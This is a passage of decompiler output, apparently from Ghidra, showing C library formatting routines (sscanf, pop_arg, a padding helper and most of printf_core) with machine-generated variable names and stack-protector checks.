  undefined8 in_XMM3_Qa;
  undefined8 in_XMM4_Qa;
  undefined8 in_XMM5_Qa;
  undefined8 in_XMM6_Qa;
  undefined8 in_XMM7_Qa;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined1 *local_d0;
  undefined1 *local_c8;
  long local_c0;
  undefined1 local_b8 [24];
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = in_XMM0_Qa;
    local_78 = in_XMM1_Qa;
    local_68 = in_XMM2_Qa;
    local_58 = in_XMM3_Qa;
    local_48 = in_XMM4_Qa;
    local_38 = in_XMM5_Qa;
    local_28 = in_XMM6_Qa;
    local_18 = in_XMM7_Qa;
  }
  local_c0 = *(long *)(in_FS_OFFSET + 0x28);
  local_d0 = &stack0x00000008;
  local_d8 = 0x18;
  local_c8 = local_b8;
  local_d4 = 0x30;
  local_a0 = in_RCX;
  local_98 = in_R8;
  local_90 = in_R9;
  iVar1 = vsnprintf(__s,__maxlen,__format,&local_d8);
  if (local_c0 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: sscanf @ 00108850
// ---------------------------------------------------------

int sscanf(char *__s,char *__format,...)

{
  char in_AL;
  int iVar1;
  undefined8 in_RCX;
  undefined8 in_RDX;
  undefined8 in_R8;
  undefined8 in_R9;
  long in_FS_OFFSET;
  undefined8 in_XMM0_Qa;
  undefined8 in_XMM1_Qa;
  undefined8 in_XMM2_Qa;
  undefined8 in_XMM3_Qa;
  undefined8 in_XMM4_Qa;
  undefined8 in_XMM5_Qa;
  undefined8 in_XMM6_Qa;
  undefined8 in_XMM7_Qa;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined1 *local_d0;
  undefined1 *local_c8;
  long local_c0;
  undefined1 local_b8 [16];
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = in_XMM0_Qa;
    local_78 = in_XMM1_Qa;
    local_68 = in_XMM2_Qa;
    local_58 = in_XMM3_Qa;
    local_48 = in_XMM4_Qa;
    local_38 = in_XMM5_Qa;
    local_28 = in_XMM6_Qa;
    local_18 = in_XMM7_Qa;
  }
  local_c0 = *(long *)(in_FS_OFFSET + 0x28);
  local_d0 = &stack0x00000008;
  local_d8 = 0x10;
  local_c8 = local_b8;
  local_d4 = 0x30;
  local_a8 = in_RDX;
  local_a0 = in_RCX;
  local_98 = in_R8;
  local_90 = in_R9;
  iVar1 = vsscanf(__s,__format,&local_d8);
  if (local_c0 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: pop_arg @ 00108910
// ---------------------------------------------------------

void pop_arg(longdouble *param_1,undefined4 param_2,uint *param_3)

{
  uint uVar1;
  ulong *puVar2;
  longdouble *plVar3;
  ushort *puVar4;
  double *pdVar5;
  int *piVar6;
  uint *puVar7;
  byte *pbVar8;
  char *pcVar9;
  short *psVar10;
  
  switch(param_2) {
  case 9:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
    break;
  case 10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      piVar6 = (int *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      piVar6 = *(int **)(param_3 + 2);
      *(int **)(param_3 + 2) = piVar6 + 2;
    }
    *(long *)param_1 = (long)*piVar6;
    return;
  case 0xb:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar7 = (uint *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar7 = *(uint **)(param_3 + 2);
      *(uint **)(param_3 + 2) = puVar7 + 2;
    }
    *(ulong *)param_1 = (ulong)*puVar7;
    return;
  case 0xf:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      psVar10 = (short *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      psVar10 = *(short **)(param_3 + 2);
      *(short **)(param_3 + 2) = psVar10 + 4;
    }
    *(long *)param_1 = (long)*psVar10;
    return;
  case 0x10:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      puVar4 = (ushort *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      puVar4 = *(ushort **)(param_3 + 2);
      *(ushort **)(param_3 + 2) = puVar4 + 4;
    }
    *(ulong *)param_1 = (ulong)*puVar4;
    return;
  case 0x11:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pcVar9 = (char *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pcVar9 = *(char **)(param_3 + 2);
      *(char **)(param_3 + 2) = pcVar9 + 8;
    }
    *(long *)param_1 = (long)*pcVar9;
    return;
  case 0x12:
    uVar1 = *param_3;
    if (uVar1 < 0x30) {
      pbVar8 = (byte *)((ulong)uVar1 + *(long *)(param_3 + 4));
      *param_3 = uVar1 + 8;
    }
    else {
      pbVar8 = *(byte **)(param_3 + 2);
      *(byte **)(param_3 + 2) = pbVar8 + 8;
    }
    *(ulong *)param_1 = (ulong)*pbVar8;
    return;
  case 0x19:
    uVar1 = param_3[1];
    if (uVar1 < 0xb0) {
      pdVar5 = (double *)((ulong)uVar1 + *(long *)(param_3 + 4));
      param_3[1] = uVar1 + 0x10;
    }
    else {
      pdVar5 = *(double **)(param_3 + 2);
      *(double **)(param_3 + 2) = pdVar5 + 1;
    }
    *param_1 = (longdouble)*pdVar5;
    return;
  case 0x1a:
    plVar3 = (longdouble *)(*(long *)(param_3 + 2) + 0xfU & 0xfffffffffffffff0);
    *(longdouble **)(param_3 + 2) = plVar3 + 1;
    *param_1 = *plVar3;
  default:
    return;
  }
  uVar1 = *param_3;
  if (0x2f < uVar1) {
    puVar2 = *(ulong **)(param_3 + 2);
    *(ulong **)(param_3 + 2) = puVar2 + 1;
    *(ulong *)param_1 = *puVar2;
    return;
  }
  *param_3 = uVar1 + 8;
  *(ulong *)param_1 = *(ulong *)((ulong)uVar1 + *(long *)(param_3 + 4));
  return;
}


// ---------------------------------------------------------
// Function: pad.part.0 @ 00108b00
// ---------------------------------------------------------

void pad_part_0(uint *param_1,char param_2,int param_3,int param_4)

{
  uint uVar1;
  uint uVar2;
  size_t __n;
  uint uVar3;
  long in_FS_OFFSET;
  undefined1 auStack_138 [264];
  long local_30;
  
  uVar2 = param_3 - param_4;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  __n = 0x100;
  if ((int)uVar2 < 0x101) {
    __n = (long)(int)uVar2;
  }
  memset(auStack_138,(int)param_2,__n);
  if ((int)uVar2 < 0x100) {
    uVar1 = *param_1;
  }
  else {
    uVar1 = *param_1;
    uVar3 = uVar2;
    do {
      while ((uVar1 & 0x20) == 0) {
        uVar3 = uVar3 - 0x100;
        __fwritex(auStack_138,0x100,param_1);
        uVar1 = *param_1;
        if (uVar3 < 0x100) goto LAB_00108b94;
      }
      uVar3 = uVar3 - 0x100;
    } while (0xff < uVar3);
LAB_00108b94:
    uVar2 = uVar2 & 0xff;
  }
  if ((uVar1 & 0x20) == 0) {
    __fwritex(auStack_138,(long)(int)uVar2,param_1);
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: printf_core @ 00108c00
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

ulong printf_core(uint *param_1,byte *param_2,uint *param_3,long param_4,long param_5)

{
  undefined8 *puVar1;
  wchar_t wVar2;
  undefined8 uVar3;
  undefined4 *puVar4;
  unkbyte10 Var5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  int *piVar10;
  long lVar11;
  undefined1 (*pauVar12) [16];
  uint *puVar13;
  undefined *puVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  uint *puVar18;
  byte *pbVar19;
  char cVar20;
  uint uVar21;
  byte *pbVar22;
  uint *extraout_RDX;
  wchar_t *pwVar23;
  undefined1 *puVar24;
  undefined1 *puVar25;
  size_t sVar26;
  uint *puVar27;
  long lVar28;
  byte bVar29;
  ulong uVar30;
  undefined1 (*pauVar31) [16];
  uint *puVar32;
  uint *puVar33;
  long lVar34;
  uint *puVar35;
  uint uVar36;
  ulong uVar37;
  undefined1 (*pauVar38) [16];
  uint uVar39;
  byte *pbVar40;
  uint *puVar41;
  ulong uVar42;
  char *pcVar43;
  char *pcVar44;
  long in_FS_OFFSET;
  bool bVar45;
  ushort in_FPUControlWord;
  longdouble in_ST0;
  longdouble lVar46;
  longdouble lVar47;
  longdouble in_ST1;
  longdouble in_ST2;
  longdouble in_ST3;
  longdouble in_ST4;
  longdouble in_ST5;
  double dVar48;
  undefined1 auVar49 [16];
  undefined1 auStack_178 [8];
  uint *local_170;
  undefined1 (*local_168) [16];
  char *local_160;
  longdouble local_158;
  uint *local_148;
  undefined1 *local_140;
  uint *local_138;
  uint *local_130;
  uint *local_128;
  long local_120;
  undefined1 local_118 [16];
  long local_108;
  uint *local_100;
  undefined8 local_f8;
  int local_f0;
  uint local_ec;
  byte *local_e8;
  uint *local_e0;
  byte *local_d8;
  uint local_d0;
  ushort local_cc;
  ushort local_ca;
  int local_bc;
  byte *local_b8;
  undefined2 uStack_b0;
  undefined6 uStack_ae;
  undefined4 local_a0;
  undefined4 local_9c;
  char local_98 [14];
  char acStack_8a [2];
  uint auStack_88 [5];
  byte local_71 [9];
  uint uStack_68;
  char local_61 [2];
  undefined4 local_5f [7];
  long local_40;
  
  puVar24 = auStack_178;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_d0 = 0;
  local_f0 = 0;
  uVar9 = 0;
  local_120 = param_5;
  local_108 = param_4;
  local_100 = param_3;
  local_e0 = param_1;
LAB_00108c60:
  pcVar44 = (char *)param_2;
  puVar13 = local_e0;
  bVar29 = *pcVar44;
  local_d0 = local_d0 + uVar9;
  pbVar22 = (byte *)pcVar44;
  if (bVar29 != 0) {
    do {
      pbVar40 = pbVar22;
      if (bVar29 == 0x25) goto LAB_00108cad;
      bVar29 = pbVar22[1];
      pbVar40 = pbVar22 + 1;
      pbVar22 = pbVar40;
      local_d8 = pbVar40;
    } while (bVar29 != 0);
    goto LAB_00108cba;
  }
  if (local_e0 != (uint *)0x0) goto LAB_0010903f;
  lVar34 = 1;
  puVar13 = local_100;
  lVar28 = local_120;
  lVar11 = local_108;
  if (local_f0 == 0) goto LAB_0010b78c;
  goto LAB_001093c1;
  while( true ) {
    pbVar22 = pbVar22 + 2;
    pbVar40 = pbVar40 + 1;
    local_d8 = pbVar22;
    if (*pbVar22 != 0x25) break;
LAB_00108cad:
    local_d8 = pbVar22;
    if (pbVar22[1] != 0x25) break;
  }
LAB_00108cba:
  puVar41 = (uint *)(pbVar40 + -(long)pcVar44);
  local_e8 = (byte *)CONCAT44(local_e8._4_4_,0x7fffffff - local_d0);
  puVar25 = puVar24;
  if ((long)(int)(0x7fffffff - local_d0) < (long)puVar41) goto LAB_00108f9e;
  uVar9 = (uint)puVar41;
  if ((local_e0 != (uint *)0x0) && ((*local_e0 & 0x20) == 0)) {
    *(undefined8 *)(puVar24 + -8) = 0x10907e;
    __fwritex(pcVar44,(long)(int)uVar9,puVar13);
  }
  puVar13 = local_100;
  if (uVar9 != 0) goto LAB_00108cf6;
  iVar15 = (int)(char)local_d8[1];
  uVar8 = iVar15 - 0x30;
  if (uVar8 < 10) {
    if (local_d8[2] == 0x24) {
      local_f0 = 1;
      iVar15 = (int)(char)local_d8[3];
      local_d8 = local_d8 + 3;
      goto LAB_00108d6d;
    }
    local_d8 = local_d8 + 1;
    uVar8 = 0xffffffff;
LAB_00108d79:
    local_ec = 0;
    do {
      uVar16 = iVar15 - 0x20;
      if ((0x12889U >> (uVar16 & 0x1f) & 1) == 0) {
        if ((char)iVar15 == '*') {
          bVar29 = local_d8[1];
          if ((int)(char)bVar29 - 0x30U < 10) {
            if (local_d8[2] != 0x24) {
              if (local_f0 != 0) goto LAB_0010902a;
              if (local_e0 != (uint *)0x0) goto LAB_00108e3b;
              local_118._0_10_ = (unkuint10)(uint6)local_118._4_6_ << 0x20;
              uVar37 = (ulong)puVar41 & 0xffffffff;
              local_f8 = (char *)CONCAT44(local_f8._4_4_,0xffffffff);
              local_d8 = local_d8 + 1;
              goto LAB_00108fe6;
            }
            if (local_e0 == (uint *)0x0) {
              uVar37 = (ulong)puVar41 & 0xffffffff;
              local_f0 = 1;
              *(undefined4 *)(local_120 + ((long)(char)bVar29 + -0x30) * 4) = 10;
              bVar29 = local_d8[3];
              pbVar22 = local_d8 + 3;
              goto joined_r0x00108e94;
            }
            local_f0 = 1;
            uVar16 = *(uint *)(local_108 + ((long)(char)bVar29 + -0x30) * 0x10);
            local_d8 = local_d8 + 3;
          }
          else {
            if (local_f0 != 0) goto LAB_0010902a;
            uVar37 = (ulong)puVar41 & 0xffffffff;
            pbVar22 = local_d8 + 1;
            if (local_e0 == (uint *)0x0) goto joined_r0x00108e94;
LAB_00108e3b:
            local_d8 = local_d8 + 1;
            uVar16 = *local_100;
            if (uVar16 < 0x30) {
              puVar18 = (uint *)((ulong)uVar16 + *(long *)(local_100 + 4));
              *local_100 = uVar16 + 8;
            }
            else {
              puVar18 = *(uint **)(local_100 + 2);
              *(uint **)(local_100 + 2) = puVar18 + 2;
            }
            local_f0 = 0;
            uVar16 = *puVar18;
          }
          bVar29 = *local_d8;
          uVar17 = local_ec | 0x2000;
          if (-1 < (int)uVar16) {
            uVar17 = local_ec;
          }
          uVar37 = (ulong)uVar16;
          local_ec = uVar17;
          pbVar22 = local_d8;
          if ((int)uVar16 < 0) {
            uVar37 = (ulong)-uVar16;
          }
          goto joined_r0x00108e94;
        }
        break;
      }
      local_d8 = local_d8 + 1;
      iVar15 = (int)(char)*local_d8;
      local_ec = local_ec | 1 << ((byte)uVar16 & 0x1f);
    } while (iVar15 - 0x20U < 0x20);
    uVar37 = (ulong)puVar41 & 0xffffffff;
    bVar29 = *local_d8;
    iVar15 = (int)(char)bVar29;
    pbVar22 = local_d8;
    if (iVar15 - 0x30U < 10) {
LAB_00108f50:
      iVar7 = (int)uVar37;
      if (0xccccccc < iVar7) goto LAB_00108f8e;
      iVar6 = (int)(char)((char)iVar15 + -0x30);
      if (iVar6 <= iVar7 * -10 + 0x7fffffff) goto LAB_00108fb0;
      pbVar22 = pbVar22 + 1;
      bVar29 = *pbVar22;
      local_d8 = pbVar22;
      while ((int)(char)bVar29 - 0x30U < 10) {
LAB_00108f8e:
        pbVar40 = pbVar22 + 1;
        pbVar22 = pbVar22 + 1;
        bVar29 = *pbVar40;
      }
      goto LAB_00108f9e;
    }
  }
  else {
    local_d8 = local_d8 + 1;
    uVar8 = 0xffffffff;
LAB_00108d6d:
    bVar29 = (byte)iVar15;
    if (iVar15 - 0x20U < 0x20) goto LAB_00108d79;
    local_ec = 0;
    uVar37 = (ulong)puVar41 & 0xffffffff;
    pbVar22 = local_d8;
  }
joined_r0x00108e94:
  local_d8 = pbVar22;
  if (bVar29 == 0x2e) {
    bVar29 = pbVar22[1];
    uVar16 = (uint)bVar29;
    if (bVar29 == 0x2a) {
      if (((int)(char)pbVar22[2] - 0x30U < 10) && (pbVar22[3] == 0x24)) {
        lVar11 = (long)(char)pbVar22[2] + -0x30;
        if (local_e0 == (uint *)0x0) {
          local_118._0_4_ = 1;
          *(undefined4 *)(local_120 + lVar11 * 4) = 10;
          uVar16 = 0;
        }
        else {
          uVar16 = (uint)*(undefined8 *)(local_108 + lVar11 * 0x10);
          local_118._0_4_ = ~uVar16 >> 0x1f;
        }
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar16);
        local_d8 = pbVar22 + 4;
      }
      else {
        if (local_f0 != 0) goto LAB_0010902a;
        if (local_e0 == (uint *)0x0) {
          local_118._0_4_ = 1;
          uVar16 = 0;
        }
        else {
          uVar16 = *local_100;
          if (uVar16 < 0x30) {
            puVar18 = (uint *)((ulong)uVar16 + *(long *)(local_100 + 4));
            *local_100 = uVar16 + 8;
          }
          else {
            puVar18 = *(uint **)(local_100 + 2);
            *(uint **)(local_100 + 2) = puVar18 + 2;
          }
          uVar16 = *puVar18;
          local_118._0_4_ = ~uVar16 >> 0x1f;
        }
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar16);
        local_d8 = pbVar22 + 2;
      }
    }
    else {
      local_d8 = pbVar22 + 1;
      if ((int)(char)bVar29 - 0x30U < 10) {
        uVar30 = (ulong)puVar41 & 0xffffffff;
        do {
          uVar17 = (uint)uVar30;
          if (uVar17 < 0xccccccd) {
            iVar15 = (int)(char)((char)uVar16 + -0x30);
            if ((int)(uVar17 * -10 + 0x7fffffff) < iVar15) {
              if ((int)(char)local_d8[1] - 0x30U < 10) {
                pbVar22 = local_d8 + 2;
                local_d8 = local_d8 + 2;
                if ((int)(char)*pbVar22 - 0x30U < 10) goto LAB_0010922c;
                local_118._0_4_ = 1;
                local_f8 = (char *)CONCAT44(local_f8._4_4_,0xffffffff);
              }
              else {
                local_118._0_4_ = 1;
                local_f8 = (char *)CONCAT44(local_f8._4_4_,0xffffffff);
                local_d8 = local_d8 + 1;
              }
              goto LAB_00108fe6;
            }
            uVar30 = (ulong)(iVar15 + uVar17 * 10);
          }
          else {
LAB_0010922c:
            uVar30 = 0xffffffff;
          }
          uVar16 = (uint)(char)local_d8[1];
          local_d8 = local_d8 + 1;
        } while (uVar16 - 0x30 < 10);
        local_f8 = (char *)CONCAT44(local_f8._4_4_,(int)uVar30);
        local_118._0_4_ = 1;
      }
      else {
        local_f8 = (char *)((ulong)local_f8._4_4_ << 0x20);
        local_118._0_4_ = 1;
      }
    }
  }
  else {
    local_118._0_10_ = (unkuint10)(uint6)local_118._4_6_ << 0x20;
    local_f8 = (char *)CONCAT44(local_f8._4_4_,0xffffffff);
  }
LAB_00108fe6:
  uVar30 = 0;
  param_2 = local_d8;
  while( true ) {
    bVar29 = *param_2;
    if (0x39 < (int)(char)bVar29 - 0x41U) goto LAB_0010902a;
    param_2 = param_2 + 1;
    bVar29 = states[(long)(int)((int)(char)bVar29 - 0x41U) + uVar30 * 0x3a];
    if (7 < bVar29 - 1) break;
    uVar30 = (ulong)bVar29;
  }
  uVar16 = (uint)bVar29;
  local_d8 = param_2;
  if (uVar16 == 0) goto LAB_0010902a;
  uVar42 = uVar30;
  lVar46 = in_ST0;
  if (uVar16 == 0x1b) {
    if (uVar8 != 0xffffffff) goto LAB_0010902a;
    if (local_e0 == (uint *)0x0) goto LAB_00108c60;
  }
  else if (uVar8 == 0xffffffff) {
    if (local_e0 == (uint *)0x0) {
LAB_0010b78c:
      local_d0 = 0;
      goto LAB_0010903f;
    }
    *(undefined8 *)(puVar24 + -8) = 0x1092b8;
    pop_arg(&local_b8,bVar29,puVar13);
    lVar46 = in_ST0;
  }
  else {
    if (local_e0 == (uint *)0x0) {
      *(uint *)(local_120 + (long)(int)uVar8 * 4) = uVar16;
      goto LAB_00108c60;
    }
    puVar1 = (undefined8 *)(local_108 + (long)(int)uVar8 * 0x10);
    local_b8 = (byte *)*puVar1;
    uVar3 = puVar1[1];
    uStack_b0 = (undefined2)uVar3;
    uStack_ae = (undefined6)((ulong)uVar3 >> 0x10);
  }
  puVar13 = local_e0;
  uVar8 = (uint)uVar37;
  if ((*local_e0 & 0x20) != 0) goto LAB_00109035;
  bVar29 = local_d8[-1];
  uVar16 = (uint)uVar30;
  iVar15 = (int)(char)bVar29;
  if ((uVar16 != 0) && ((bVar29 & 0xf) == 3)) {
    iVar15 = (int)(char)(bVar29 & 0xdf);
  }
  uVar17 = local_ec & 0xfffeffff;
  if ((local_ec & 0x2000) == 0) {
    uVar17 = local_ec;
  }
  iVar7 = 0;
  local_ec = uVar17;
  switch(iVar15) {
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x61:
  case 0x65:
  case 0x66:
  case 0x67:
    if ((local_118[0] & (byte)((ulong)local_f8 >> 0x18) >> 7) != 0) goto LAB_00108f9e;
    iVar7 = 0x200;
    if (uVar16 == 5) {
      iVar7 = 0x1cb8;
    }
    iVar6 = 0x7b;
    if (uVar16 == 5) {
      iVar6 = 0x727;
    }
    lVar47 = (longdouble)CONCAT28(uStack_b0,local_b8);
    lVar11 = -(ulong)(iVar7 + 0xfU & 0x3ff0);
    local_bc = 0;
    local_140 = puVar24;
    *(longdouble *)(puVar24 + lVar11 + -0x10) = lVar47;
    local_118._0_10_ = lVar47;
    local_128._0_4_ = uVar8;
    local_130._0_4_ = iVar15;
    *(undefined8 *)(puVar24 + lVar11 + -0x18) = 0x1095c2;
    iVar7 = __signbitl();
    iVar15 = (uint)local_130;
    if (iVar7 == 0) {
      lVar47 = (longdouble)local_118._0_10_;
      if ((local_ec & 0x800) == 0) {
        bVar45 = (local_ec & 1) != 0;
        local_130 = (uint *)CONCAT44(local_130._4_4_,(uint)bVar45);
        local_138 = (uint *)&DAT_00115162;
        if (!bVar45) {
          local_138 = (uint *)&DAT_0011515d;
        }
      }
      else {
        local_130 = (uint *)CONCAT44(local_130._4_4_,1);
        local_138 = (uint *)&DAT_0011515f;
      }
    }
    else {
      local_130 = (uint *)CONCAT44(local_130._4_4_,1);
      local_138 = (uint *)&DAT_0011515c;
      lVar47 = -(longdouble)local_118._0_10_;
    }
    local_148 = (uint *)CONCAT44(local_148._4_4_,iVar15);
    *(longdouble *)(puVar24 + lVar11 + -0x10) = lVar47;
    local_118._0_10_ = lVar47;
    *(undefined8 *)(puVar24 + lVar11 + -0x18) = 0x10961a;
    lVar47 = in_ST5;
    iVar15 = __fpclassifyl();
    puVar13 = local_e0;
    Var5 = local_118._0_10_;
    uVar37 = (ulong)local_148 & 0xffffffff;
    if (iVar15 < 2) {
      if (((ulong)local_148 & 0x20) == 0) {
        puVar14 = &DAT_0011517b;
        if (NAN((longdouble)local_118._0_10_)) {
          puVar14 = &DAT_00115177;
        }
      }
      else {
        puVar14 = &DAT_00115173;
        if (NAN((longdouble)local_118._0_10_)) {
          puVar14 = &DAT_0011516f;
        }
      }
      uVar9 = (uint)local_130 + 3;
      bVar45 = (int)uVar9 < (int)(uint)local_128;
      in_ST0 = lVar46;
      uVar8 = (uint)local_128;
      if (((local_ec & 0x2000) == 0) && (bVar45)) {
        uVar37 = (ulong)local_128 & 0xffffffff;
        local_f8 = (char *)CONCAT44(local_f8._4_4_,(uint)local_128);
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a6f0;
        pad_part_0(puVar13,0x20,uVar37,uVar9);
        in_ST0 = lVar46;
        uVar8 = (uint)local_f8;
      }
      puVar41 = local_e0;
      puVar13 = local_138;
      if ((*local_e0 & 0x20) == 0) {
        lVar28 = (long)(int)(uint)local_130;
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a972;
        __fwritex(puVar13,lVar28,puVar41);
        uVar8 = (uint)local_f8;
        if ((*puVar41 & 0x20) == 0) {
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a992;
          __fwritex(puVar14,3,puVar41);
          uVar8 = (uint)local_f8;
        }
      }
      if ((((local_ec ^ 0x2000) & 0x12000) == 0) && (bVar45)) {
LAB_0010a723:
        puVar13 = local_e0;
        local_ec = uVar8;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a741;
        pad_part_0(puVar13,0x20,uVar8,uVar9);
        uVar8 = local_ec;
      }
LAB_0010a748:
      puVar24 = local_140;
      if ((int)uVar9 < (int)uVar8) {
        uVar9 = uVar8;
      }
      goto LAB_00108cf6;
    }
    local_118._0_4_ = (uint)local_148;
    *(unkbyte10 *)(puVar24 + lVar11 + -0x10) = Var5;
    *(undefined8 *)(puVar24 + lVar11 + -0x18) = 0x109659;
    in_ST0 = in_ST1;
    in_ST1 = in_ST2;
    in_ST2 = in_ST3;
    in_ST3 = in_ST4;
    in_ST4 = in_ST5;
    in_ST5 = lVar47;
    frexpl(&local_bc,uVar37,*(undefined8 *)(puVar24 + lVar11 + -8));
    uVar9 = local_118._0_4_;
    uVar8 = (uint)local_128;
    lVar46 = lVar46 + lVar46;
    local_118._0_4_ = local_118._0_4_ | 0x20;
    if (lVar46 == (longdouble)0) {
      if (local_118._0_4_ == 0x61) {
LAB_0010af8c:
        puVar13 = (uint *)((long)local_138 + 9);
        if ((uVar9 & 0x20) == 0) {
          puVar13 = local_138;
        }
        iVar15 = (uint)local_130 + 2;
        local_138 = puVar13;
        if ((uint)local_f8 < 0x10) {
          local_148 = (uint *)CONCAT44(local_148._4_4_,(uint)local_130 + 2);
          iVar15 = (uint)local_f8 * -4;
          local_130 = (uint *)CONCAT44(local_130._4_4_,uVar9);
          local_158 = lVar46;
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b336;
          dVar48 = scalbn(DAT_001154b0,iVar15 + 0x3f);
          local_118._0_8_ = dVar48;
          lVar46 = (longdouble)dVar48;
          uVar9 = (uint)local_130;
          uVar8 = (uint)local_128;
          iVar15 = (uint)local_148;
          if ((char)*local_138 == '-') {
            lVar46 = -((-local_158 - lVar46) + lVar46);
          }
          else {
            lVar46 = (local_158 + lVar46) - lVar46;
          }
        }
        puVar13 = local_e0;
        iVar7 = -local_bc;
        if (0 < local_bc) {
          iVar7 = local_bc;
        }
        if (iVar7 < 10) {
          if (local_bc != 0) {
            acStack_8a[1] = (char)iVar7 + '0';
            goto LAB_0010b2f3;
          }
          acStack_8a[1] = '0';
          pcVar44 = acStack_8a + 1;
          cVar20 = '+';
        }
        else {
          uVar37 = (long)iVar7;
          pcVar44 = acStack_8a + 2;
          do {
            pcVar43 = pcVar44;
            cVar20 = (char)(uVar37 / 10);
            pcVar43[-1] = (char)uVar37 + cVar20 * -10 + '0';
            bVar45 = 99 < uVar37;
            uVar37 = uVar37 / 10;
            pcVar44 = pcVar43 + -1;
          } while (bVar45);
          pcVar44 = pcVar43 + -2;
          pcVar43[-2] = cVar20 + '0';
          if (pcVar44 == acStack_8a + 2) {
            acStack_8a[1] = '0';
LAB_0010b2f3:
            pcVar44 = acStack_8a + 1;
          }
          cVar20 = ((byte)(local_bc >> 0x1f) & 2) + 0x2b;
        }
        pcVar44[-1] = cVar20;
        local_130 = (uint *)(pcVar44 + -2);
        pcVar44[-2] = (byte)uVar9 + 0xf;
        local_cc = in_FPUControlWord | 0xc00;
        puVar41 = &uStack_68;
        do {
          iVar7 = (int)ROUND(lVar46);
          local_118._0_4_ = iVar7;
          puVar18 = (uint *)((long)puVar41 + 1);
          lVar46 = (lVar46 - (longdouble)iVar7) * (longdouble)_DAT_00115480;
          *(byte *)puVar41 = xdigits[iVar7] | (byte)uVar9 & 0x20;
          if (puVar41 == &uStack_68) {
            if (((longdouble)0 == lVar46) && ((int)(uint)local_f8 < 1)) {
              if ((local_ec & 8) != 0) {
                *(byte *)((long)puVar41 + 1) = 0x2e;
                puVar18 = (uint *)((long)puVar41 + 2);
              }
              break;
            }
            *(byte *)((long)puVar41 + 1) = 0x2e;
            puVar18 = (uint *)((long)puVar41 + 2);
          }
          puVar41 = puVar18;
        } while (lVar46 != (longdouble)0);
        local_128 = (uint *)(acStack_8a + (2 - (long)local_130));
        puVar25 = local_140;
        local_ca = in_FPUControlWord;
        if ((0x7ffffffd - (long)local_128) - (long)iVar15 < (long)(int)(uint)local_f8)
        goto LAB_00108f9e;
        local_148 = (uint *)((long)puVar18 - (long)&uStack_68);
        iVar6 = (int)local_148;
        iVar7 = iVar6;
        if (((uint)local_f8 != 0) && ((long)((long)local_148 + -1) <= (long)(int)(uint)local_f8)) {
          iVar7 = (uint)local_f8 + 2;
        }
        iVar7 = iVar7 + (int)local_128;
        local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar7);
        local_118._0_4_ = (int)local_128 + iVar6;
        uVar9 = iVar15 + iVar7;
        in_ST5 = in_ST4;
        if ((local_ec & 0x12000) == 0) {
          if ((int)uVar8 <= (int)uVar9) {
            if ((*local_e0 & 0x20) == 0) goto LAB_0010b449;
LAB_0010b1d3:
            iVar15 = (uint)local_f8 - local_118._0_4_;
            if (iVar15 < 1) goto LAB_0010a748;
            bVar45 = (int)uVar8 <= (int)uVar9;
            goto LAB_0010b1ee;
          }
          local_158 = (longdouble)CONCAT64(local_158._4_6_,uVar8);
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b1c3;
          pad_part_0(puVar13,0x20,uVar8,uVar9);
          uVar8 = local_158._0_4_;
          if ((*puVar13 & 0x20) != 0) goto LAB_0010b1d3;
LAB_0010b449:
          puVar41 = local_e0;
          puVar13 = local_138;
          local_158 = (longdouble)CONCAT64(local_158._4_6_,uVar8);
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b466;
          __fwritex(puVar13,(long)iVar15,puVar41);
          bVar45 = (int)local_158._0_4_ <= (int)uVar9;
          uVar8 = local_158._0_4_;
          if ((((local_ec ^ 0x10000) & 0x12000) == 0) && (!bVar45)) {
